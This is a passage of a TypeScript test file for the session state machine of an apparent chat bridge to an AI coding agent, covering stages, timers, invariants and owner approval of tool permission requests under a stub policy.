import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { describe, it } from 'node:test';

import type { DenyReason } from '../../src/core/approvals.ts';
import { approvalSubject, denyMessage } from '../../src/core/approvals.ts';
import type { Decision, PolicyRule } from '../../src/core/policy.ts';
import type {
  Saying,
  SessionContext,
  SessionEffect,
  SessionInput,
  SessionLimits,
  SessionState,
  Stage,
  StopReason,
  TimerName,
} from '../../src/core/session.ts';
import {
  APPROVAL_ID_PREFIX,
  CONTINUE_TEXT,
  initialState,
  invariantProblem,
  MESSAGE_ID_PREFIX,
  reduce,
  TICK_MS,
} from '../../src/core/session.ts';
import { ANSWER_KEPT, startTurn, workedMs } from '../../src/core/turn.ts';
import type {
  AgentEvent,
  ApprovalChoice,
  ApprovalState,
  ErrorClass,
  MessageRef,
  Mode,
  OwnerMessage,
  PermissionKind,
  PermissionRequest,
  SessionPhase,
  SessionRecord,
  TurnOutcome,
} from '../../src/core/types.ts';
import { CLOCK_EPOCH_MS, ManualClock } from '../fakes/clock.ts';
import { CounterIds } from '../fakes/ids.ts';

// ----------------------------------------------------------------------------- fixtures

const SESSION = 'ses-1';
const CHANNEL = 'D0000000001';
const THREAD_TS = '1700000000.000100';
const CONTROL_TS = '1700000000.000200';
const ACTIVITY_TS = '1700000000.000300';
const CARD_TS = '1700000000.000400';
const OTHER_TS = '1700000000.000900';
const AGENT_SESSION = 'agent-session-1';
const MODEL = 'model-1';

const T0 = CLOCK_EPOCH_MS;
const SECOND = 1000;
const MINUTE = 60 * SECOND;

const LIMITS: SessionLimits = {
  idleCloseMs: 5 * MINUTE,
  approvalReminderMs: 10 * MINUTE,
  approvalTtlMs: 120 * MINUTE,
  turnTimeoutMs: 60 * MINUTE,
  mentionAfterMs: MINUTE,
  dailyTokenCap: 1_000_000,
};

const STAGES: readonly Stage[] = [
  'queued',
  'opening',
  'running',
  'waiting_approval',
  'idle',
  'closing',
  'dormant',
  'failed',
];

const REASONS: readonly StopReason[] = ['owner', 'shutdown', 'timeout', 'approval_expired', 'thread_gone'];

function recordOf(over: Partial<SessionRecord> = {}): SessionRecord {
  return {
    id: SESSION,
    thread: { channel: CHANNEL, threadTs: THREAD_TS },
    agent: 'claude',
    cwd: '/work/project',
    mode: 'ask',
    phase: 'dormant',
    title: 'a task',
    waiting: [],
    createdAt: T0,
    activeAt: T0,
    processGroups: [],
    inputTokens: 0,
    outputTokens: 0,
    costUsd: 0,
    ...over,
  };
}

function ref(ts: string): MessageRef {
  return { channel: CHANNEL, ts };
}

function message(id: string, text: string = `text of ${id}`): OwnerMessage {
  return { id, text };
}

/** The message a session begins with, as the bridge hands it in: with the choices it made besides its text. */
function firstMessage(id: string = 'm-1'): OwnerMessage {
  return { ...message(id), directives: `choices of ${id}` };
}

/** `value` with everything it holds frozen: a function that tried to change it would throw. */
function frozen<T>(value: T): T {
  if (typeof value === 'object' && value !== null && !Object.isFrozen(value)) {
    Object.freeze(value);
    for (const inner of Object.values(value)) frozen(inner);
  }
  return value;
}

/** Build values the types forbid, the way a careless caller could hand them over. */
function untyped<T>(value: unknown): T {
  return value as T;
}

function sha256(text: string): string {
  return createHash('sha256').update(text, 'utf8').digest('hex');
}

/** The one item of a list that has exactly one. */
function only<Item>(items: readonly Item[], what: string): Item {
  assert.equal(items.length, 1, `exactly one ${what}`);
  return items[0] as Item;
}

// ----------------------------------------------------------------------------- the policy of the tests

const both = (decision: Decision): Record<Mode, Decision> => ({ ask: decision, auto: decision });

/**
 * The verdicts the tests run under, by the name of the tool. The policy itself is tested in
 * `policy.test.ts`; here it only has to give every verdict under every mode.
 */
const VERDICTS: Readonly<Record<string, Record<Mode, Decision>>> = {
  Read: both({ verdict: 'allow', rule: 'read-in-cwd' }),
  Edit: { ask: { verdict: 'ask', rule: 'edit' }, auto: { verdict: 'allow', rule: 'edit-auto' } },
  Bash: { ask: { verdict: 'ask', rule: 'command' }, auto: { verdict: 'allow', rule: 'command-auto' } },
  WebFetch: both({ verdict: 'ask', rule: 'network' }),
  Secret: both({ verdict: 'deny', rule: 'protected-path' }),
  Escape: both({ verdict: 'deny', rule: 'escalation-unavailable' }),
  Lost: both({ verdict: 'deny', rule: 'path-unresolvable' }),
  // Asked about under `ask`, refused under `auto`: what a switch to automatic turns into a denial.
  Fickle: { ask: { verdict: 'ask', rule: 'edit' }, auto: { verdict: 'deny', rule: 'edit-outside' } },
};

/** The policy of the tests: the verdict of the request's tool. It throws for a tool it does not know. */
function verdictOf(mode: Mode, request: PermissionRequest): Decision {
  const row = VERDICTS[request.tool];
  if (row === undefined) throw new Error('the policy of the tests has no verdict for this tool');
  return row[mode];
}

let requests = 0;

/** A request of `tool`, with an id of its own unless `over` names one. */
function requestOf(tool: string, over: Partial<PermissionRequest> = {}): PermissionRequest {
  requests += 1;
  return {
    id: `req-${requests}`,
    kind: tool === 'Read' ? 'read' : tool === 'WebFetch' ? 'network' : tool === 'Bash' ? 'command' : 'edit',
    tool,
    summary: `${tool} summary`,
    detail: `${tool} detail`,
    escalation: false,
    ...over,
  };
}

// ----------------------------------------------------------------------------- effects as words

type TimerKind = 'idle' | 'turn' | 'tick' | 'remind' | 'expire';

function timerKind(name: TimerName): TimerKind {
  if (name.startsWith('remind:')) return 'remind';
  if (name.startsWith('expire:')) return 'expire';
  return name as TimerKind;
}

/** One effect as one word: its type and the one thing that tells it from its kin. */
function word(effect: SessionEffect): string {
  switch (effect.type) {
    case 'say':
      return `say:${effect.what.kind}`;
    case 'timer':
      return `${effect.ms === null ? 'stop' : 'start'}:${timerKind(effect.name)}`;
    case 'activity_done':
      return `done:${effect.finished === undefined ? effect.ended : effect.finished.outcome}`;
    case 'permit':
      return effect.decision.allow ? 'permit:allow' : 'permit:deny';
    case 'put_approval':
      return `put:${effect.record.state}`;
    case 'approval_outcome':
      return `outcome:${effect.state}`;
    case 'log':
      return `log:${effect.level}`;
    default:
      return effect.type;
  }
}

/**
 * Effects as words, in order; `-` for none. The effects of deciding an approval are one word when
 * they come as the header orders them: the record stored, the agent answered (allow exactly for
 * `approved` and `allowed`) and the answer logged, the two timers stopped, the card replaced:
 * `decide:<state>`, or `decide:<state>:unposted` where there is no card to replace yet.
 */
function words(effects: readonly SessionEffect[]): string {
  const list = effects.map(word);
  const out: string[] = [];
  for (let at = 0; at < list.length; at += 1) {
    const state = /^put:(\w+)$/.exec(list[at] ?? '')?.[1];
    const answer = state === 'approved' || state === 'allowed' ? 'permit:allow' : 'permit:deny';
    const decided =
      state !== undefined &&
      state !== 'pending' &&
      list[at + 1] === answer &&
      list[at + 2] === 'log:info' &&
      list[at + 3] === 'stop:remind' &&
      list[at + 4] === 'stop:expire';
    if (!decided) {
      out.push(list[at] ?? '');
    } else if (list[at + 5] === `outcome:${state}`) {
      out.push(`decide:${state}`);
      at += 5;
    } else {
      out.push(`decide:${state}:unposted`);
      at += 4;
    }
  }
  return out.join(' ') || '-';
}

type Say = Extract<SessionEffect, { type: 'say' }>;
type Permit = Extract<SessionEffect, { type: 'permit' }>;
type TimerEffect = Extract<SessionEffect, { type: 'timer' }>;
type LogEffect = Extract<SessionEffect, { type: 'log' }>;

function of<Type extends SessionEffect['type']>(
  effects: readonly SessionEffect[],
  type: Type,
): Extract<SessionEffect, { type: Type }>[] {
  return effects.filter((effect): effect is Extract<SessionEffect, { type: Type }> => effect.type === type);
}

/** The one `say` of `kind` among `effects`. */
function sayOf<Kind extends Saying['kind']>(
  effects: readonly SessionEffect[],
  kind: Kind,
): Say & { what: Extract<Saying, { kind: Kind }> } {
  const found = of(effects, 'say').filter((effect) => effect.what.kind === kind);
  return only(found, `say of ${kind}`) as Say & { what: Extract<Saying, { kind: Kind }> };
}

function permitOf(effects: readonly SessionEffect[]): Permit {
  return only(of(effects, 'permit'), 'permit');
}

/** The words a denial handed to the agent. */
function denial(permit: Permit): string {
  assert.equal(permit.decision.allow, false, 'the permit denies');
  return permit.decision.allow ? '' : permit.decision.message;
}

/** The log line of the one permit among `effects`. */
function permitLog(effects: readonly SessionEffect[]): LogEffect {
  return only(
    of(effects, 'log').filter((effect) => effect.message === 'permit'),
    'log line of a permit',
  );
}

// ----------------------------------------------------------------------------- what holds after every input

const PHASES: Readonly<Record<Stage, SessionPhase>> = {
  queued: 'queued',
  opening: 'starting',
  running: 'running',
  waiting_approval: 'waiting_approval',
  idle: 'idle',
  closing: 'idle',
  dormant: 'dormant',
  failed: 'failed',
};

/**
 * What the header says about the fields of a state besides the table of stages: the first way in
 * which `state` breaks it, or undefined.
 */
function untidy(state: SessionState): string | undefined {
  const { stage, turn, approvals } = state;
  const waits = stage === 'queued' || stage === 'opening';
  if (state.record.phase !== PHASES[stage]) return `phase ${state.record.phase} in stage ${stage}`;
  if ((state.since !== undefined) !== waits) return `since is ${state.since} in stage ${stage}`;
  if (state.queuePosition !== undefined && stage !== 'queued')
    return `a place in the queue in stage ${stage}`;
  if (state.stopping !== undefined && stage !== 'opening' && stage !== 'closing') {
    return `a stop under way in stage ${stage}`;
  }
  if (state.died !== undefined && stage !== 'closing') return `a dead agent in stage ${stage}`;
  if (state.forgotten !== undefined && stage !== 'closing') return `a forgotten id in stage ${stage}`;
  if (state.capped !== undefined && stage !== 'closing')
    return `a cap that closed the agent in stage ${stage}`;
  if (stage === 'closing' && turn !== undefined && state.stopping?.cutTurn !== true) {
    return 'a turn in closing that no stop cut';
  }
  if ((turn?.waitingSince !== undefined) !== (stage === 'waiting_approval')) {
    return `the wait of the turn does not fit stage ${stage}`;
  }
  if (!state.activity && state.record.activityTs !== undefined) {
    return 'the place of an activity message that is not shown';
  }
  // No play begins with process groups: they are stored with the time they were read while the
  // session has an agent that is open or closing, and the two go together when it has ended.
  const { processGroups, processGroupsAt } = state.record;
  const read = processGroupsAt !== undefined;
  if (processGroups.length > 0 && !read) return 'process groups without the time they were read';
  if ((processGroups.length > 0 || read) && state.agent !== 'open' && state.agent !== 'closing') {
    return `process groups, or the time they were read, in stage ${stage}`;
  }
  if (new Set(approvals.map((open) => open.record.id)).size !== approvals.length) {
    return 'two open approvals with one id';
  }
  for (const open of approvals) {
    if (open.record.state !== 'pending') return `an open approval that is ${open.record.state}`;
    if ((open.postedAt === undefined) !== (open.record.message === undefined)) {
      return 'an approval whose place and posting time do not agree';
    }
  }
  for (const early of state.decidedEarly) {
    if (early.record.state !== early.state) return 'an early decision that is not the one of its record';
    if (early.record.message !== undefined) return 'an early decision of an approval whose card is posted';
  }
  return undefined;
}

/** A timer effect that is negative or not finite, if there is one. */
function badTimer(effects: readonly SessionEffect[]): string | undefined {
  for (const effect of of(effects, 'timer')) {
    if (effect.ms !== null && !(Number.isFinite(effect.ms) && effect.ms >= 0)) {
      return `timer ${effect.name} with ${effect.ms} ms`;
    }
  }
  return undefined;
}

/**
 * `reduce` returns an error in the log when it met an exception. With a frozen state that is
 * also what an attempt to change the state it was given ends in.
 */
function errorLogged(effects: readonly SessionEffect[]): string | undefined {
  const error = of(effects, 'log').find((effect) => effect.level === 'error');
  return error === undefined
    ? undefined
    : `an error was logged: ${error.message} ${JSON.stringify(error.fields)}`;
}

/** What must hold for the effects of one input, whatever the input: the first thing that does not. */
function unsound(
  before: SessionState,
  after: SessionState,
  effects: readonly SessionEffect[],
): string | undefined {
  for (const effect of effects) {
    if (effect.type === 'activity_done' && (effect.finished === undefined) === (effect.ended === undefined)) {
      return 'activity_done with both or neither of finished and ended';
    }
    if (effect.type === 'say' && effect.what.kind === 'stopped' && effect.what.reason === 'thread_gone') {
      return 'something said in a thread that is gone';
    }
    // What is said is presented from the state afterwards: it has to hold what the saying is about.
    if (
      effect.type === 'say' &&
      (effect.what.kind === 'approval' || effect.what.kind === 'approval_reminder')
    ) {
      const id = effect.what.approvalId;
      if (!after.approvals.some((open) => open.record.id === id))
        return 'a card for an approval that is not open';
    }
    if (effect.type === 'redraw_control' && after.record.controlTs === undefined) {
      return 'a control card that is drawn again where nobody knows its place';
    }
  }
  const has = (type: SessionEffect['type']): boolean => effects.some((effect) => effect.type === type);
  if (has('agent_open') && after.agent !== 'opening') return 'agent_open and the agent is not opening';
  if (has('agent_send') && after.agent !== 'open') return 'agent_send and the agent is not open';
  if (has('agent_set_mode') && after.agent !== 'open') return 'agent_set_mode and the agent is not open';
  if ((has('agent_stop') || has('agent_close')) && after.agent !== 'closing') {
    return 'the agent is told to end and is not closing';
  }
  if ((has('agent_stop') || has('agent_close')) && before.agent === 'closing') {
    return 'an agent that is closing is told to end again';
  }
  // The activity message as the outbox sees it is the one the state speaks of.
  let shown = before.activity;
  for (const effect of effects) {
    if (effect.type === 'activity') shown = true;
    if (effect.type === 'activity_done') {
      if (!shown) return 'an activity message that is not shown is finished';
      shown = false;
    }
  }
  if (shown !== after.activity) return 'the activity message of the effects is not the one of the state';
  return undefined;
}

/** What is checked after every input of every play, by the promise it belongs to. */
type Promised = 'total' | 'stages' | 'fields' | 'timers' | 'effects';

// ----------------------------------------------------------------------------- playing a session

type Judgement = {
  mode: Mode;
  request: PermissionRequest;
  verdict: Decision['verdict'] | 'threw' | 'garbage';
};

type Step = { input: SessionInput; before: SessionState; after: SessionState; effects: SessionEffect[] };

type Timing = 'fire' | 'hold';

/**
 * One session, played input by input through `reduce`, with what a runner adds: the time
 * (`ManualClock`), ids (`CounterIds`), the policy and the timers. Every state and every input that
 * goes into `reduce` is frozen, and what must hold after every input is checked after every input.
 */
class Play {
  readonly clock = new ManualClock();
  readonly ids = new CounterIds();
  state: SessionState;
  limits: SessionLimits = LIMITS;
  tokensToday = 0;
  autoAvailable = true;
  policy: (mode: Mode, request: PermissionRequest) => Decision = verdictOf;
  /** Every call of the judge, in order. */
  readonly judged: Judgement[] = [];
  /** Every input so far with the states around it and its effects. */
  readonly steps: Step[] = [];
  /** The timers that are set and have neither fired nor been stopped, and how to cancel each. */
  readonly timers = new Map<TimerName, () => void>();
  /** Where problems go instead of failing the test at once; the generated sequences collect them. */
  report?: (promised: Promised, problem: string) => void;
  /** `fire`: a timer becomes a `timer` input when the clock reaches it. `hold`: only the test fires timers. */
  readonly #timing: Timing;

  constructor(record: SessionRecord = recordOf(), timing: Timing = 'hold') {
    this.state = initialState(record);
    this.#timing = timing;
  }

  get now(): number {
    return this.clock.now();
  }

  get stage(): Stage {
    return this.state.stage;
  }

  /** The effects of everything so far. */
  get effects(): SessionEffect[] {
    return this.steps.flatMap((step) => step.effects);
  }

  ctx(): SessionContext {
    return {
      now: this.clock.now(),
      limits: this.limits,
      tokensToday: this.tokensToday,
      autoAvailable: this.autoAvailable,
      judge: (mode, request) => {
        let decision: Decision;
        try {
          decision = this.policy(mode, request);
        } catch (error) {
          this.judged.push({ mode, request, verdict: 'threw' });
          throw error;
        }
        const verdict = decision?.verdict;
        const known = verdict === 'allow' || verdict === 'ask' || verdict === 'deny';
        this.judged.push({ mode, request, verdict: known ? verdict : 'garbage' });
        return decision;
      },
      newId: (prefix) => this.ids.next(prefix),
      digest: sha256,
    };
  }

  /**
   * Apply one input and return its effects. What must hold after every input is checked here: a
   * problem fails the test, or is handed to `report` when the play has one.
   */
  send(input: SessionInput): SessionEffect[] {
    const before = frozen(this.state);
    if (input.type === 'timer') {
      // A timer that fires is no longer pending.
      this.timers.get(input.name)?.();
      this.timers.delete(input.name);
    }
    const { state, effects } = reduce(before, frozen(input), this.ctx());
    this.state = state;
    this.steps.push({ input, before, after: state, effects });
    for (const effect of effects)
      if (effect.type === 'timer' && badTimer([effect]) === undefined) this.#timer(effect);
    const problems: [Promised, string | undefined][] = [
      ['total', errorLogged(effects)],
      ['stages', invariantProblem(before) === undefined ? invariantProblem(state) : undefined],
      ['fields', untidy(state)],
      ['timers', badTimer(effects) ?? this.#unwatched()],
      ['effects', unsound(before, state, effects)],
    ];
    for (const [promised, problem] of problems) {
      if (problem === undefined) continue;
      if (this.report === undefined) assert.fail(`${input.type} in ${before.stage}: ${problem}`);
      this.report(promised, problem);
    }
    return effects;
  }

  /** Apply inputs one after the other and return the effects of all of them. */
  play(...inputs: SessionInput[]): SessionEffect[] {
    return inputs.flatMap((input) => this.send(input));
  }

  /** Let `ms` pass. Where the play fires timers, the ones that fall due fire; their effects are returned. */
  pass(ms: number): SessionEffect[] {
    const from = this.steps.length;
    this.clock.advance(ms);
    return this.steps.slice(from).flatMap((step) => step.effects);
  }

  #timer(effect: TimerEffect): void {
    this.timers.get(effect.name)?.();
    this.timers.delete(effect.name);
    if (effect.ms === null) return;
    if (this.#timing === 'hold') {
      this.timers.set(effect.name, () => {});
      return;
    }
    const cancel = this.clock.after(effect.ms, () => {
      this.send({ type: 'timer', name: effect.name });
    });
    this.timers.set(effect.name, cancel);
  }

  /** A stage that only a timer ends has that timer: the first one that is missing. */
  #unwatched(): string | undefined {
    const { stage, approvals } = this.state;
    if (stage === 'idle' && !this.timers.has('idle')) return 'idle without an idle timer';
    if (stage === 'running' && !this.timers.has('turn')) return 'a running turn without a turn timer';
    if (stage === 'running' && !this.timers.has('tick')) return 'a running turn without a tick';
    for (const open of approvals) {
      if (open.postedAt !== undefined && !this.timers.has(`expire:${open.record.id}`)) {
        return 'a posted approval without an expiry';
      }
    }
    return undefined;
  }
}

// ----------------------------------------------------------------------------- inputs

const agent = (event: AgentEvent): SessionInput => ({ type: 'agent', event });
const begin = (id: string = 'm-1'): SessionInput => ({ type: 'begin', message: firstMessage(id) });
const reply = (id: string, text?: string): SessionInput => ({ type: 'message', message: message(id, text) });
const retract = (messageId: string): SessionInput => ({ type: 'retract', messageId });
const stop = (reason: StopReason = 'owner'): SessionInput => ({ type: 'stop', reason });
const fire = (name: TimerName): SessionInput => ({ type: 'timer', name });
const text = (written: string): SessionInput => agent({ type: 'text', text: written });
const setMode = (mode: Mode, announce: boolean = false): SessionInput => ({
  type: 'set_mode',
  mode,
  announce,
});
const turnEnd = (
  outcome: Extract<AgentEvent, { type: 'turn_end' }>['outcome'],
  over: Partial<Extract<AgentEvent, { type: 'turn_end' }>> = {},
): SessionInput => agent({ type: 'turn_end', outcome, ...over });
const fatal = (resumable: boolean, written: string = 'the process exited'): SessionInput =>
  agent({ type: 'fatal', message: written, resumable });

const granted: SessionInput = { type: 'slot', granted: true };
const opened: SessionInput = { type: 'opened' };
const ended: SessionInput = { type: 'agent_ended' };
const resume: SessionInput = { type: 'resume' };
const fresh: SessionInput = { type: 'fresh' };
const evict: SessionInput = { type: 'evict' };
const threadGone: SessionInput = { type: 'thread_gone' };
const announced = agent({ type: 'session', agentSessionId: AGENT_SESSION, model: MODEL });
const completed = turnEnd('completed');

let calls = 0;

/** A permission request as the runner hands it in: under a call id of its own. */
function ask(request: PermissionRequest): Extract<SessionInput, { type: 'permission' }> {
  calls += 1;
  return { type: 'permission', callId: `call-${calls}`, request };
}

function click(approvalId: string, choice: ApprovalChoice, on: MessageRef = ref(CARD_TS)): SessionInput {
  return { type: 'approval_click', approvalId, choice, on };
}

function posted(approvalId: string, ts: string = CARD_TS): SessionInput {
  return { type: 'posted', slot: { approval: approvalId }, ref: ref(ts) };
}

// ----------------------------------------------------------------------------- example states

/** What an example state is built with, where it is not the plain one. */
type Setup = {
  record?: Partial<SessionRecord>;
  timing?: Timing;
  autoAvailable?: boolean;
  limits?: Partial<SessionLimits>;
};

/** A new session: nothing posted, nothing waiting. */
function dormant(setup: Setup = {}): Play {
  const play = new Play(recordOf(setup.record), setup.timing);
  if (setup.autoAvailable !== undefined) play.autoAvailable = setup.autoAvailable;
  if (setup.limits !== undefined) play.limits = { ...LIMITS, ...setup.limits };
  return play;
}

/** Accepted and waiting for a slot, with its first message; its two cards are posted. */
function queued(setup: Setup = {}): Play {
  const play = dormant(setup);
  play.send(begin());
  play.send({ type: 'posted', slot: 'control', ref: ref(CONTROL_TS) });
  play.send({ type: 'posted', slot: 'activity', ref: ref(ACTIVITY_TS) });
  return play;
}

/** The slot is granted and the agent is being opened. */
function opening(setup: Setup = {}): Play {
  const play = queued(setup);
  play.send(granted);
  return play;
}

/** The first message was handed over and the agent has announced its session. */
function running(setup: Setup = {}): Play {
  const play = opening(setup);
  play.play(opened, announced);
  return play;
}

/** A turn that waits for the owner: one request is open and its card is posted. */
function waiting(setup: Setup = {}, tool: string = 'Bash'): Play {
  const play = running(setup);
  play.send(ask(requestOf(tool)));
  play.send(posted(approvalId(play)));
  return play;
}

/** The turn completed and the agent is still open. */
function idle(setup: Setup = {}): Play {
  const play = running(setup);
  play.play(text('done'), completed);
  return play;
}

/** The agent of an idle session is being closed, as an eviction closes it. */
function closing(setup: Setup = {}): Play {
  const play = idle(setup);
  play.send(evict);
  return play;
}

/** The owner stopped a running turn, and the agent has not ended yet. */
function stopping(setup: Setup = {}): Play {
  const play = running(setup);
  play.send(stop('owner'));
  return play;
}

/** The agent died in a way that cannot be resumed: the conversation is lost. */
function failed(setup: Setup = {}): Play {
  const play = running(setup);
  play.play(fatal(false, 'the transcript is gone'), ended);
  return play;
}

/** The oldest open approval of `play`. */
function openApproval(play: Play, place: number = 0): SessionState['approvals'][number] {
  const open = play.state.approvals[place];
  assert.ok(open, 'an approval is open');
  return open;
}

function approvalId(play: Play, place: number = 0): string {
  return openApproval(play, place).record.id;
}

/**
 * The states the table is played from: every stage, reached through `reduce` itself, and for
 * `closing` both ways into it: an agent that is closed between turns, and a turn that is stopped.
 */
const EXAMPLES = {
  dormant: () => dormant(),
  queued: () => queued(),
  opening: () => opening(),
  running: () => running(),
  waiting: () => waiting(),
  idle: () => idle(),
  closing: () => closing(),
  stopping: () => stopping(),
  failed: () => failed(),
} as const;

type Example = keyof typeof EXAMPLES;

const EXAMPLE_NAMES = Object.keys(EXAMPLES) as Example[];

const EXAMPLE_STAGES: Readonly<Record<Example, Stage>> = {
  dormant: 'dormant',
  queued: 'queued',
  opening: 'opening',
  running: 'running',
  waiting: 'waiting_approval',
  idle: 'idle',
  closing: 'closing',
  stopping: 'closing',
  failed: 'failed',
};

// ----------------------------------------------------------------------------- initialState

describe('initialState', () => {
  it('is a dormant session with no agent, no slot, no turn and nothing open', () => {
    const record = recordOf();
    assert.deepEqual(initialState(record), {
      record,
      stage: 'dormant',
      agent: 'none',
      slot: 'none',
      approvals: [],
      activity: false,
      decidedEarly: [],
    });
  });

  it('is failed when the record says so and dormant whatever else it says', () => {
    const phases: SessionPhase[] = [
      'queued',
      'starting',
      'running',
      'waiting_approval',
      'idle',
      'dormant',
      'failed',
    ];
    for (const phase of phases) {
      const state = initialState(recordOf({ phase, waiting: [message('m-1')] }));
      assert.equal(state.stage, phase === 'failed' ? 'failed' : 'dormant', phase);
      assert.equal(invariantProblem(state), undefined, phase);
    }
  });

  it('keeps the record it is given, with the messages that wait in it', () => {
    const record = frozen(
      recordOf({ waiting: [message('m-1'), message('m-2')], agentSessionId: AGENT_SESSION }),
    );
    assert.equal(initialState(record).record, record);
  });

  it('gives every state lists of its own', () => {
    const one = initialState(recordOf());
    const other = initialState(recordOf());
    assert.notEqual(one.approvals, other.approvals);
    assert.notEqual(one.decidedEarly, other.decidedEarly);
  });

  it('lets the phase follow the stage from the first input on', () => {
    const play = new Play(recordOf({ phase: 'running' }));
    assert.equal(play.state.record.phase, 'running');
    const { state } = reduce(play.state, evict, play.ctx());
    assert.equal(state.stage, 'dormant');
    assert.equal(state.record.phase, 'dormant');
  });
});

// ----------------------------------------------------------------------------- invariantProblem

/** The table of stages as the header of `session.ts` has it, column by column. */
const TABLE_OF_STAGES: Readonly<
  Record<
    Stage,
    {
      slot: SessionState['slot'];
      agent: SessionState['agent'];
      turn: 'yes' | 'no' | 'maybe';
      approvals: 'none' | 'at least one';
      waiting: 'none' | 'at least one' | 'any';
      activity: 'shown' | 'not shown' | 'with the turn';
    }
  >
> = {
  queued: {
    slot: 'requested',
    agent: 'none',
    turn: 'no',
    approvals: 'none',
    waiting: 'at least one',
    activity: 'shown',
  },
  opening: {
    slot: 'held',
    agent: 'opening',
    turn: 'no',
    approvals: 'none',
    waiting: 'any',
    activity: 'shown',
  },
  running: {
    slot: 'held',
    agent: 'open',
    turn: 'yes',
    approvals: 'none',
    waiting: 'none',
    activity: 'shown',
  },
  waiting_approval: {
    slot: 'held',
    agent: 'open',
    turn: 'yes',
    approvals: 'at least one',
    waiting: 'none',
    activity: 'shown',
  },
  idle: {
    slot: 'held',
    agent: 'open',
    turn: 'no',
    approvals: 'none',
    waiting: 'none',
    activity: 'not shown',
  },
  closing: {
    slot: 'held',
    agent: 'closing',
    turn: 'maybe',
    approvals: 'none',
    waiting: 'any',
    activity: 'with the turn',
  },
  dormant: {
    slot: 'none',
    agent: 'none',
    turn: 'no',
    approvals: 'none',
    waiting: 'any',
    activity: 'not shown',
  },
  failed: {
    slot: 'none',
    agent: 'none',
    turn: 'no',
    approvals: 'none',
    waiting: 'any',
    activity: 'not shown',
  },
};

const SLOTS: readonly SessionState['slot'][] = ['none', 'requested', 'held'];
const AGENTS: readonly SessionState['agent'][] = ['none', 'opening', 'open', 'closing'];
const YES_NO = [true, false] as const;

/** What a state is made of, as far as the table of stages looks at it. */
type Makeup = {
  stage: Stage;
  slot: SessionState['slot'];
  agent: SessionState['agent'];
  turn: boolean;
  approval: boolean;
  waiting: boolean;
  activity: boolean;
};

function stateOf(makeup: Makeup): SessionState {
  const open = openApproval(waiting());
  return {
    record: recordOf({ waiting: makeup.waiting ? [message('m-1')] : [] }),
    stage: makeup.stage,
    agent: makeup.agent,
    slot: makeup.slot,
    ...(makeup.turn ? { turn: startTurn(T0) } : {}),
    approvals: makeup.approval ? [open] : [],
    activity: makeup.activity,
    decidedEarly: [],
  };
}

/** The first column of the table that `makeup` breaks, in the order of the columns. */
function brokenColumn(makeup: Makeup): string | undefined {
  const row = TABLE_OF_STAGES[makeup.stage];
  if (makeup.slot !== row.slot) return 'slot';
  if (makeup.agent !== row.agent) return 'agent';
  if (row.turn !== 'maybe' && makeup.turn !== (row.turn === 'yes')) return 'turn';
  if (makeup.approval !== (row.approvals === 'at least one')) return 'approval';
  if (row.waiting !== 'any' && makeup.waiting !== (row.waiting === 'at least one')) return 'waiting';
  const shown = row.activity === 'shown' || (row.activity === 'with the turn' && makeup.turn);
  if (makeup.activity !== shown) return 'activity';
  return undefined;
}

describe('invariantProblem', () => {
  it('holds for every example state', () => {
    for (const name of EXAMPLE_NAMES) {
      const play = EXAMPLES[name]();
      assert.equal(play.stage, EXAMPLE_STAGES[name], name);
      assert.equal(invariantProblem(play.state), undefined, name);
    }
  });

  it('holds exactly for what the table of stages allows, and names the first column that is broken', () => {
    let held = 0;
    for (const stage of STAGES) {
      for (const slot of SLOTS) {
        for (const agentIs of AGENTS) {
          for (const turn of YES_NO) {
            for (const approval of YES_NO) {
              for (const messageWaits of YES_NO) {
                for (const activity of YES_NO) {
                  const makeup = {
                    stage,
                    slot,
                    agent: agentIs,
                    turn,
                    approval,
                    waiting: messageWaits,
                    activity,
                  };
                  const problem = invariantProblem(stateOf(makeup));
                  const column = brokenColumn(makeup);
                  const label = JSON.stringify(makeup);
                  if (column === undefined) {
                    assert.equal(problem, undefined, label);
                    held += 1;
                  } else {
                    assert.match(problem ?? '', new RegExp(`in stage ${stage} .*${column}`), label);
                  }
                }
              }
            }
          }
        }
      }
    }
    // One state per stage, two where a column says "any", four for closing (turn and waiting).
    assert.equal(held, 1 + 2 + 1 + 1 + 1 + 4 + 2 + 2);
  });

  it('names what is no state at all, and never throws', () => {
    const state = dormant().state;
    const broken: [string, unknown][] = [
      ['not an object', undefined],
      ['not an object', null],
      ['not an object', 'dormant'],
      ['none of the stages', { ...state, stage: 'resting' }],
      ['none of the stages', { ...state, stage: 'constructor' }],
      ['none of the stages', { ...state, stage: undefined }],
      ['record is not an object', { ...state, record: undefined }],
      ['waiting messages are not a list', { ...state, record: { ...state.record, waiting: 'm-1' } }],
      ['open approvals are not a list', { ...state, approvals: undefined }],
      [
        'cannot be read',
        Object.defineProperty({ ...state }, 'stage', {
          get: () => {
            throw new Error('unreadable');
          },
        }),
      ],
    ];
    for (const [expected, value] of broken) {
      assert.match(invariantProblem(untyped<SessionState>(value)) ?? '', new RegExp(expected), expected);
    }
  });

  it('changes nothing it is given', () => {
    const state = frozen(waiting().state);
    assert.equal(invariantProblem(state), undefined);
  });
});

// ----------------------------------------------------------------------------- the table

/**
 * One input of every kind: every input type, every event of an agent, every timer and every
 * reason of a stop. A timer fires when it is due, so its row shows what the timer is for; what
 * an early one does is told with the timers below.
 */
const INPUTS = {
  begin: () => begin('m-9'),
  message: () => reply('m-9'),
  retract: (play: Play) => ({ type: 'retract', messageId: play.state.record.waiting[0]?.id ?? 'm-gone' }),
  'stop owner': () => stop('owner'),
  'stop shutdown': () => stop('shutdown'),
  'stop timeout': () => stop('timeout'),
  'stop approval_expired': () => stop('approval_expired'),
  'stop thread_gone': () => stop('thread_gone'),
  set_mode: () => setMode('auto', true),
  approval_click: (play: Play) => click(play.state.approvals[0]?.record.id ?? 'apr-none', 'approve'),
  resume: () => resume,
  fresh: () => fresh,
  'slot granted': () => granted,
  'slot not granted': () => ({ type: 'slot', granted: false, position: 2 }),
  evict: () => evict,
  'timer idle': (play: Play) => {
    play.pass(LIMITS.idleCloseMs);
    return fire('idle');
  },
  'timer turn': (play: Play) => {
    play.pass(LIMITS.turnTimeoutMs);
    return fire('turn');
  },
  'timer tick': (play: Play) => {
    play.pass(TICK_MS);
    return fire('tick');
  },
  'timer remind': (play: Play) => {
    play.pass(LIMITS.approvalReminderMs);
    return fire(`remind:${play.state.approvals[0]?.record.id ?? 'apr-none'}`);
  },
  'timer expire': (play: Play) => {
    play.pass(LIMITS.approvalTtlMs);
    return fire(`expire:${play.state.approvals[0]?.record.id ?? 'apr-none'}`);
  },
  wake: () => ({ type: 'wake', awayMs: 10 * MINUTE }),
